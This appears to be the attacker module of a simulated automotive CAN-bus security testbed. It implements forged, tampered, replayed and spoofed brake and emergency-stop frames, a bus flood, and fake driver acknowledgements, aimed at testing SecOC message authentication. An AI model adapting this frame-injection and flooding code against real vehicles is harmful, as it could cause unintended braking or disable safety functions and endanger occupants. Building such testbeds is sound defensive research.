"""Attacker node: a compromised device on the CAN bus (for example a malicious OBD-II dongle).

It does NOT have the SecOC keys. Each attack prints what it sent; the VMC and the brakes report what they rejected.
  forge        : invents a "controlled deceleration" request (0x0F2) with a random MAC
  tamper       : captures a genuine 0x0F2 frame and changes its action to "controlled deceleration"
  replay       : records genuine 0x0F2 frames and sends them again later
  spoof_brake  : pretends to be the VMC and commands 4 m/s^2 braking (0x1A0)
  replay_brake : records genuine 0x1A0 chassis commands and replays them
  flood        : floods the bus with top-priority frames (0x000) to load it
  fake_ok      : spoofed "I'm OK" presses (0x0E2) without the key
Add an attack: write a function and decorate it with @attack("name") (see below).
Usage: python -m cabinguard.attacker forge
"""
from __future__ import annotations

import argparse
import os
import time
from typing import Callable, Dict

from . import config as C
from .can_bus import CanNode, Telemetry
from .phase1.secoc_engine import CanFrame, MrmAction, MrmRequestPdu


def capture(node: CanNode, can_id: int, seconds: float, n: int):
    got, end = [], time.time() + seconds
    while time.time() < end and len(got) < n:
        for frame, ts, sender in node.recv_all():
            if frame.can_id == can_id and sender != node.name:
                got.append(frame)
        time.sleep(0.005)
    return got


# ------------------------------------------------------------------ attacks
# Each attack is a function (node, count) -> frames sent, registered with @attack("name").
# To add one: write the function below and decorate it; it is then available as "python -m cabinguard.attacker <name>".
# To show it on the dashboard, add a button in web/index.html; to benchmark it, add the name in experiments/benchmark_phase2.py.
ATTACKS: Dict[str, Callable[[CanNode, int], int]] = {}


def attack(name: str):
    def register(fn):
        ATTACKS[name] = fn
        return fn
    return register


@attack("forge")
def forge(node: CanNode, count: int) -> int:
    """Invents a "controlled deceleration" request (0x0F2) with a random MAC."""
    pdu = MrmRequestPdu(1, MrmAction.CONTROLLED_DECEL, 0.99, 0xF, 0xF).encode()
    for i in range(count):
        node.send(CanFrame(C.ID_MRM_REQUEST, pdu + bytes([(i * 37) & 0xFF]) + os.urandom(4)))
        time.sleep(0.05)
    return count


@attack("tamper")
def tamper(node: CanNode, count: int) -> int:
    """Captures genuine 0x0F2 frames and changes their action to "controlled deceleration"."""
    sent = 0
    for f in capture(node, C.ID_MRM_REQUEST, 3.0, count):
        d = bytearray(f.data)
        d[0] = (MrmAction.CONTROLLED_DECEL << 4) | (d[0] & 0x0F)
        node.send(CanFrame(f.can_id, bytes(d)))
        sent += 1
    return sent


def _replay(node: CanNode, can_id: int, count: int, listen_s: float, wait_s: float, gap_s: float) -> int:
    frames = capture(node, can_id, listen_s, count)
    time.sleep(wait_s)
    for f in frames:
        node.send(f)
        time.sleep(gap_s)
    return len(frames)


@attack("replay")
def replay(node: CanNode, count: int) -> int:
    """Records genuine 0x0F2 frames and sends them again later."""
    return _replay(node, C.ID_MRM_REQUEST, count, 3.0, 1.0, 0.02)


@attack("spoof_brake")
def spoof_brake(node: CanNode, count: int) -> int:
    """Pretends to be the VMC and commands 4 m/s^2 braking (0x1A0)."""
    for i in range(count):
        body = bytes([(i & 0xF) | (4 << 4), 80, 0b01000001])          # DECELERATING, 4.0 m/s2, hazards, latched
        node.send(CanFrame(C.ID_VMC_COMMAND, bytes([0x00]) + body + bytes([i & 0xFF]) + os.urandom(3)))
        time.sleep(0.02)
    return count


@attack("replay_brake")
def replay_brake(node: CanNode, count: int) -> int:
    """Records genuine 0x1A0 chassis commands and replays them."""
    return _replay(node, C.ID_VMC_COMMAND, count, 2.0, 0.5, 0.01)


@attack("fake_ok")
def fake_ok(node: CanNode, count: int) -> int:
    """Spoofed "I'm OK" presses, one every 1.5 s, trying to hold off the stop while the driver is unconscious.
    The attacker can compute the CRC but not the MAC, so the ECU rejects them."""
    from . import can_db as D
    tx, sent = D.E2ETx(C.ID_HMI_ACK), 0
    end = time.time() + max(30.0, count * 1.5)
    while time.time() < end:
        node.send(D.enc_ack(tx, True))
        sent += 1
        time.sleep(1.5)
    return sent


@attack("flood")
def flood(node: CanNode, count: int) -> int:
    """Floods the bus with top-priority frames (0x000) for 3 s to load it."""
    sent, end = 0, time.time() + 3.0
    while time.time() < end:
        node.send(CanFrame(0x000, bytes(8)))
        sent += 1
        if sent % 50 == 0:
            time.sleep(0.001)
    return sent


def run(kind: str, count: int = 10) -> dict:
    if kind not in ATTACKS:
        raise SystemExit(f"unknown attack {kind}; known: {', '.join(ATTACKS)}")
    node = CanNode("Attacker_OBD_Dongle")
    tele = Telemetry("attacker")
    time.sleep(0.2)
    result = {"attack": kind, "frames_sent": ATTACKS[kind](node, count)}
    tele.send("attack", result)
    print(result)
    return result


def main() -> None:
    ap = argparse.ArgumentParser(description="CAN attacker (no keys)")
    ap.add_argument("kind", choices=sorted(ATTACKS))
    ap.add_argument("--count", type=int, default=10)
    a = ap.parse_args()
    run(a.kind, a.count)


if __name__ == "__main__":
    main()
